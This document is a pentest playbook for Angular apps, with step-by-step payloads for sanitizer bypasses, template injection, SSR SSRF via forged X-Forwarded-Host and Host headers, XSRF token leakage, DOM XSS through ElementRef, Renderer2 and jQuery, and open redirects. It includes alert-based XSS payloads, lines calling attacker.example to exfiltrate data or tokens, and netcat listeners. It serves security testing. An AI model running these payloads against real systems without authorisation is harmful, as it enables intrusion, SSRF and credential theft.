# Angular Pentest Field Playbook

## Recon: identify the Angular build

**When to use:** Target is a SPA or SSR app built with Angular; do this before any payload work to pick the right sink class (CSR vs SSR).

1. Confirm the framework and version from served assets.

```bash
curl -s https://target/ | grep -oE '<app-root|ng-version="[^"]+"|<script[^>]+src="[^"]*(main|runtime|vendor)[^"]*"'
```

2. Locate the compiled bundles and the sourcemap pointer.

```bash
curl -s https://target/ | grep -oE 'src="[^"]+\.js"'
curl -sI https://target/main.js | grep -i source-map
curl -s https://target/main.js | tail -c 200
```

3. Recover source when the map is public.

```bash
curl -s https://target/main.js.map -o main.map
```

4. Parse `angular.json` build config semantics: `sourceMap.scripts|styles|vendor|hidden`. `hidden: true` omits the `//# sourceMappingURL=` comment but still generates a map; `scripts: false` prevents retrieval of the map but the compiled JS is still served.

5. If the map is unavailable, grep the compiled JS for the sink patterns in the sections below (compiled output preserves identifiers and string literals).

## Angular.json / tsconfig inventory

**When to use:** You have repo access or a leaked source map; you need the workspace layout and build defaults.

| Path | Purpose |
|---|---|
| `angular.json` | workspace + project build config (source maps, budgets, output paths) |
| `tsconfig.json` | TS compiler options (target, strict, etc.) |
| `src/app/app.module.ts` | root NgModule / bootstrap |
| `src/app/app.component.ts` | root component class + logic |
| `src/app/app.component.html` | root template |
| `src/app/app-routing.module.ts` | routes / redirects |
| `src/lib/` | libraries |

```bash
cat angular.json tsconfig.json
grep -rn "sourceMap\|hidden\|vendor" angular.json
```

## Sourcemap recovery

**When to use:** Build sets `sourceMap.scripts: true` (or `hidden: true`) and the map file is still reachable.

1. Fetch the map referenced by `//# sourceMappingURL=` at the end of the bundle.

```bash
curl -s https://target/main.js | grep -oE 'sourceMappingURL=.*'
curl -s https://target/main.js.map -o main.map
```

2. Rebuild original paths and sourcesContent from the map.

```bash
python3 - <<'EOF'
import json
m=json.load(open('main.map'))
for s,c in zip(m.get('sources',[]),m.get('sourcesContent',[])):
    if c: open('src/'+s.replace('../','').lstrip('/'),'w').write(c)
EOF
```

3. If `hidden` is set, the pointer is stripped; probe common names.

```bash
for n in main.js.map index.js.map polyfills.js.map vendor.js.map runtime.js.map bundle.js.map app.js.map; do
  code=$(curl -s -o /dev/null -w '%{http_code}' https://target/$n); echo "$code $n";
done
```

## Binding and sanitization model

**When to use:** Deciding whether a template sink can execute script, and which security context applies.

1. Classify the binding you found.

| Binding syntax | Direction | Sanitization |
|---|---|---|
| `{{ value }}` | data → view | context-sensitive HTML text encoding |
| `[prop]="v"` | data → view | sanitized per target context |
| `(evt)="f()"` | view → data | none (handler) |
| `[(ngModel)]="v"` | two-way | none on the value itself |
| `[attr.x]="v"` | attribute | attribute-context sanitization |
| `[class.x]`, `[style.x]` | class/style | class/style context |

2. Enumerate the six `SecurityContext` values to reason about a sink: `NONE`, `HTML`, `STYLE`, `URL`, `SCRIPT`, `RESOURCE_URL`.

3. Determine the actual context of a sink — `RESOURCE_URL` context applies to URLs loaded and executed as code (e.g. `<iframe src>`, `<script src>`), `URL` context applies to ordinary URL attributes (`<a href>`). A `javascript:` URI in a plain `<a href>` is not the same sink as a script-executing resource URL.

4. In source maps, search for template expressions and sanitizer calls.

```bash
grep -rn "bypassSecurityTrust\|SecurityContext\|innerHTML\|outerHTML\|srcdoc" src/
```

## BypassSecurityTrust* misuse

**When to use:** Source review (map, repo, or bundle grep) shows `DomSanitizer` trust methods fed with user-controllable values. Precondition: any Angular version; these APIs exist since v2 and are still present in current releases.

1. Enumerate trust calls in code or bundle.

```bash
grep -rn "bypassSecurityTrustUrl\|bypassSecurityTrustResourceUrl\|bypassSecurityTrustHtml\|bypassSecurityTrustScript\|bypassSecurityTrustStyle" src/ dist/
```

2. Trace the argument back to a request/query/route parameter.

3. Test each trust context with the matching payload; the sink must match the context.

```ts
//app.component.ts
this.trustedUrl = this.sanitizer.bypassSecurityTrustUrl('javascript:alert()');
this.trustedResourceUrl = this.sanitizer.bypassSecurityTrustResourceUrl("https://attacker.example/x.png");
this.trustedHtml = this.sanitizer.bypassSecurityTrustHtml(" <img src=x onerror=alert(1)> ");
this.trustedScript = this.sanitizer.bypassSecurityTrustScript("alert('bypassSecurityTrustScript')");
this.trustedStyle = this.sanitizer.bypassSecurityTrustStyle('background-image: url(https://attacker.example/exfil/a)');
```

4. Expected outcomes by context:

| Method | Result of payload | Signal |
|---|---|---|
| `bypassSecurityTrustUrl` | `javascript:` URI survives into the bound attribute | click the element, `javascript:` executes |
| `bypassSecurityTrustResourceUrl` | URL loaded/executed as code | request hits your listener |
| `bypassSecurityTrustHtml` | markup inserted raw | injected element appears in DOM; `<script>` inserted this way does **not** execute (DOM insertion semantics) |
| `bypassSecurityTrustScript` | script string trusted | the string executes only where the app inserts it as script |
| `bypassSecurityTrustStyle` | CSS trusted | CSS-injected request reaches your listener |

5. CSS exfil check: bind the style to an element and watch for outbound request to your host.

```bash
nc -nlvp 8080
```

6. Also flag misuse of `sanitize()` with the wrong context: `sanitize(SecurityContext.URL, htmlContent)` does not make HTML safe.

## SVG script URL bindings

**When to use:** Template contains `<script>` inside SVG whose `href`/`xlink:href` is bound to data. Precondition: affected Angular compiler sanitizer schema where these attributes were not classified as executable resource URLs (older Angular releases; check the shipped `@angular/compiler` version).

1. Locate the sink.

```bash
grep -rn "<script\|xlink:href\|svg" src/ | head -50
```

2. Bind a controlled external script URL and confirm the browser loads it.

```html
<script href="https://attacker.example/x.js"></script>
```

3. Try a data URI.

```
data:text/javascript,alert(1)
```

4. Confirm execution in the browser console / network tab. Note: a normal HTML `<a href>` is **not** the same sink and does not satisfy this test.

## i18n- attribute URL sanitization bypass

**When to use:** Template marks a URL-bearing attribute for translation (`i18n-href`, `i18n-action`, `i18n-formaction`, `i18n-src`, other `i18n-` markers). Precondition: affected Angular build where the i18n marker path skipped URL sanitization.

1. Find i18n markers on URL attributes.

```bash
grep -rn "i18n-href\|i18n-action\|i18n-formaction\|i18n-src\|i18n-" src/
```

2. Both conditions are required: the `i18n-<attribute>` marker **and** an attacker-controlled binding. A translated label alone is not vulnerable.

3. Send `javascript:alert(1)` through the app's URL field.

4. Inspect the rendered attribute in DevTools before clicking or submitting it — confirm the value is unescaped/unfiltered.

5. Verify execution by activating the attribute.

## HTML injection via innerHTML / outerHTML / srcdoc

**When to use:** User input is bound to `innerHTML`, `outerHTML`, or an iframe `srcdoc`. Angular sanitizes with `SecurityContext.HTML`, so benign markup survives and executable constructs are stripped.

1. Find the binding.

```bash
grep -rn "innerHTML\|outerHTML\|srcdoc" src/
```

2. Establish the baseline: benign markup renders, script tags are stripped.

```
<h1>test</h1>
```

3. Escalate only when a sanitizer discrepancy, a bypass, or an unsafe sink exists. Confirm by observing the injected element in the DOM (not just in the raw response).

```ts
//app.component.ts
export class AppComponent {
  test = " <img src=x onerror=alert(1)> ";
}
```

4. Treat surviving markup as HTML injection even when script execution is blocked — it enables UI redress, phishing, and clickjacking-style chaining.

## Template injection (CSR)

**When to use:** User input reaches a template string that the app compiles at runtime, or reaches an interpolation in a context that is compiled rather than treated as data. Precondition: runtime template compilation (`TemplateRef`/`innerHTML`-style compiled templates, dynamic `ComponentFactory`), not ordinary `{{ }}` interpolation, which treats input as data.

1. Confirm the input is compiled as a template, not interpolated as data.

2. Test the standard expression payload.

```
{{constructor.constructor('alert(1)')()}}
```

3. Contextual variants for the available scope properties and variables.

```
{{constructor.constructor('alert(1)')()}}
```

4. If `<`/`>`/quotes are filtered, build the JavaScript string without blacklisted characters (string concatenation with `String.fromCharCode`, or `atob`-style decoding) and confirm execution.

5. Success = code execution in the page origin.

## Template injection (SSR / Angular Universal)

**When to use:** Target uses Angular Universal (SSR). Precondition: SSR enabled; the same template language is used, so CSR payloads apply.

1. Detect SSR.

```bash
curl -s https://target/ | grep -oE '<script id="ng-state"|ng-server-context|ngh="[0-9]+"|data-ngh'
```

2. Run the CSR template-injection payloads against SSR-rendered input fields.

3. Third-party template engines (Pug, Handlebars) inside an Angular SSR stack use different syntax — pivot to those engines' own injection syntax.

## SSR fallback raw-content serialization

**When to use:** SSR app binds attacker text inside `<noscript>`, `<iframe>`, `<noembed>`, or `<noframes>`. Precondition: affected `@angular/platform-server` version where the DOM emulation serialized these elements without escaping the matching closing tag.

1. Locate the fallback element in the rendered template.

```bash
curl -s https://target/ | grep -oE '<noscript[^>]*>|<iframe[^>]*>|<noembed[^>]*>|<noframes[^>]*>'
```

2. Inject a matching closing tag plus a harmless execution marker.

```
</noscript><img src=x onerror=alert(1)>
```

3. Compare the **raw HTTP response** with the hydrated DOM: the injected element must be parsed *outside* the fallback element.

4. Note: critical-CSS inlining can trigger a second parse/serialization step — re-test with inlined critical CSS enabled.

5. Client-side interpolation of the same value stays safe; the bug is server-side serialization.

## SSR origin steering via forwarded headers

**When to use:** SSR deployment performs relative `HttpClient` requests during rendering. Precondition: server-side relative `HttpClient` calls (absolute URLs are unaffected) and an edge proxy that does not overwrite client-supplied forwarding headers.

1. Send a request with `X-Forwarded-Host` pointing at your listener plus a cache-busting query.

```bash
curl -s -D- 'https://target/?cb=1' \
  -H 'X-Forwarded-Host: attacker.example' \
  -H 'X-Forwarded-Proto: https' \
  -H 'X-Forwarded-Port: 443' -o /dev/null
```

2. Confirm an outbound server-side request to your listener. **A changed HTML page alone does not prove SSRF** — you must see the server connect out.

```bash
nc -nlvp 8080
```

3. Check whether `Authorization` or other credentials accompany the outbound request.

4. Source review: trace `REQUEST`-derived URLs and relative `HttpClient` calls.

5. Determine whether the proxy overwrites forwarded headers (send `X-Forwarded-Host` and observe the effective host in the app).

## SSR double-port Host parser differential

**When to use:** SSR target with `allowedHosts` configured. Precondition: affected `@angular/platform-server` versions where a strict URL parser skipped allowlist validation while the server DOM parser still accepted the host for relative request resolution.

1. Send a malformed double-port `Host` on an isolated target.

```bash
curl -s -D- 'https://target/' -H 'Host: attacker.example:80:80' -o /dev/null
```

2. Confirm with a request to your listener — an allowlist rejection at the proxy, or no relative server fetch, makes the case inapplicable.

```bash
nc -nlvp 8080
```

## SSR transfer-state cache leak

**When to use:** Authenticated SSR pages. Precondition: SSR + hydration transfer cache (`<script id="ng-state">`); hierarchical `HttpClient` setups using `withRequestsMadeViaParent()` are the affected pattern where a parent interceptor can add credentials after the child cache decision.

1. Read the serialized state in the raw response.

```bash
curl -s -b cookies.txt https://target/account | grep -oE '<script id="ng-state"[^>]*>.*</script>' | head -c 2000
```

2. Compare the state across two accounts and an anonymous request.

```bash
curl -s -b a.txt https://target/account -o a.html
curl -s -b b.txt https://target/account -o b.html
diff <(grep -oE 'ng-state[^>]*>.*' a.html) <(grep -oE 'ng-state[^>]*>.*' b.html)
```

3. Look for fields the visible page never renders (tokens, emails, IDs, permissions).

4. If a shared cache serves one account's HTML to another, the serialized state leaks the first account's response. Verify actual response headers and cache behavior — the mere presence of `ng-state` is not a flaw.

## XSRF token leakage via URL parser differences

**When to use:** App passes an attacker-influenced URL to a mutating `HttpClient` method (`post`, `put`, `delete`). Precondition: affected Angular releases whose absolute-URL check used a regex that disagreed with the browser URL parser. The browser sends the request cross-origin; the interceptor may still attach `X-XSRF-TOKEN`.

1. Make the app request a URL containing a backslash, which the browser treats as a slash.

```
/\listener.example/path
```

2. Watch your listener for the token-bearing request.

```bash
nc -nlvp 8080
```

3. CORS precondition: the listener must permit the origin **and** the custom header in the preflight, otherwise the browser never sends the token-bearing request. Configure accordingly:

```
Access-Control-Allow-Origin: https://target
Access-Control-Allow-Headers: X-XSRF-TOKEN
```

4. Control: a plain `//listener.example/path` must be recognized as cross-origin by the interceptor and must **not** carry the token.

## DOM XSS via document.write / createElement

**When to use:** User input reaches `document.write()`, `document.createElement()` + attribute assignment, or similar direct DOM APIs.

1. Find direct DOM usage.

```bash
grep -rn "document.write\|document.createElement\|appendChild\|setAttribute" src/
```

2. Test each write path.

```ts
document.open();
document.write(" <img src=x onerror=alert(document.domain)> ");
document.close();
```

```ts
var a = document.createElement('img');
a.src = '1';
a.setAttribute('onerror', 'alert(1)');
document.body.appendChild(a);
```

```ts
var d = document.createElement('script');
var y = document.createTextNode("alert(1)");
d.appendChild(y);
document.body.appendChild(d);
```

## DOM XSS via ElementRef

**When to use:** Code touches `nativeElement` — Angular docs state `ElementRef` is a last resort. Precondition: attacker-controlled value reaches the DOM write.

1. Locate usage.

```bash
grep -rn "ElementRef\|nativeElement" src/
```

2. Test `nativeElement` writes.

```ts
constructor(private elementRef: ElementRef) {
  const s = document.createElement('script');
  s.type = 'text/javascript';
  s.textContent = 'alert("Hello World")';
  this.elementRef.nativeElement.appendChild(s);
}
```

## DOM XSS via Renderer2

**When to use:** App uses `Renderer2` — it abstracts the DOM but `setAttribute()` has no XSS prevention, and `setProperty()` writes raw values.

1. Locate usage.

```bash
grep -rn "Renderer2\|setAttribute\|setProperty" src/
```

2. Test `setAttribute()` with an event handler attribute.

```ts
this.renderer2.setAttribute(this.img.nativeElement, 'src', '1');
this.renderer2.setAttribute(this.img.nativeElement, 'onerror', 'alert(1)');
```

3. Test `setProperty()` on `innerHTML`.

```ts
this.renderer2.setProperty(this.img.nativeElement, 'innerHTML', ' <img src=x onerror=alert(1)> ');
```

4. Lower-value siblings: `setStyle()`, `createComment()`, `setValue()` — check for CSS injection but expect no script execution.

## DOM XSS via jQuery

**When to use:** App bundles jQuery alongside Angular. Precondition: any jQuery API accepting an HTML string executes scripts in the inserted markup.

1. Detect jQuery usage.

```bash
grep -rn "from 'jquery'\|require('jquery')\|\$(" src/ | head
```

2. Test `.html()`.

```ts
$("p").html(" <img src=x onerror=alert(1)> ");
```

3. Test `$.parseHTML()` — it does not run scripts unless `keepScripts` is explicitly `true`, but execution is still possible indirectly via attributes.

```ts
html = $.parseHTML(str, document, false);
$palias.append(html);
```

4. Any jQuery constructor or method that accepts an HTML string (`html()`, `append()`, `prepend()`, `before()`, `after()`, `replaceWith()`, `wrap()`, `$(html)`) is a candidate sink — enumerate them in the bundle.

```bash
grep -oE '\.(html|append|prepend|before|after|replaceWith|wrap)\(' dist/main.js | sort | uniq -c
```

## Open redirect via DOM navigation sinks

**When to use:** User input reaches a navigation API. Enumerate the sink, then test whether the value can point off-origin.

| Sink | Notes |
|---|---|
| `window.location.href` / `document.location.href` | canonical redirect setter |
| `window.location.assign()` / `document.location.assign()` | loads the given URL |
| `window.location.replace()` / `document.location.replace()` | redirects without adding a history entry |
| `window.open(url, "_blank")` | new tab; also an XSS sink for `javascript:` |

1. Find the sinks.

```bash
grep -rn "location.href\|location.assign\|location.replace\|window.open" src/
```

2. Test each with a controlled external URL.

```ts
window.location.href = "https://attacker.example/about";
window.location.assign("https://attacker.example/about");
window.location.replace("http://attacker.example/about");
window.open("https://attacker.example/about", "_blank");
```

3. `javascript:` schema variants give DOM XSS through the same sinks (`javascript://` with a trailing comment to neutralize the host part).

4. Confirm navigation actually leaves the origin (browser URL bar / request log), and check `replace()` leaves no back-history entry.

## Open redirect via Angular Document / Location / Router

**When to use:** Angular-specific navigation services instead of raw DOM APIs.

1. `DOCUMENT` is the DOM document — same sinks apply.

```ts
constructor(@Inject(DOCUMENT)) private document: Document) {}
goToUrl(): void { this.document.location.href = 'https://attacker.example/about'; }
```

2. `Location` service — `go()`, `replaceState()`, `prepareExternalUrl()` — resolves against the app origin; it does not redirect off-domain.

```ts
this.location.go("http://attacker.example/about");
// Result: http://localhost:4200/http://attacker.example/about
```

3. `Router` routes and navigation stay in-domain; the redirect target is appended as a path segment.

```ts
const routes: Routes = [{ path: '', redirectTo: 'https://attacker.example', pathMatch: 'full' }];
this.router.navigate(['PATH']);
this.router.navigateByUrl('URL');
```

4. Only report Angular-router issues if navigation actually lands off-origin — path concatenation is not a redirect.

## Review checklist for a target

**When to use:** Wrapping up an Angular assessment; confirm coverage before reporting.

| Check | Evidence to capture |
|---|---|
| Sourcemaps disabled | `angular.json` `sourceMap` flags; 404 on `.map` |
| Untrusted input interpolated/sanitized | template diff with trust context |
| No template control | no runtime-compiled template path |
| `bypassSecurityTrust*` never fed untrusted input | grep results per method |
| Untrusted input not passed to `ElementRef`/`Renderer2`/`Document`/jQuery sinks | sink list |
| SSR enabled | `ng-state` / `ng-server-context` in response |
| `allowedHosts` configured | SSR config |
| CORS reflects origin + `X-XSRF-TOKEN` | preflight response headers |
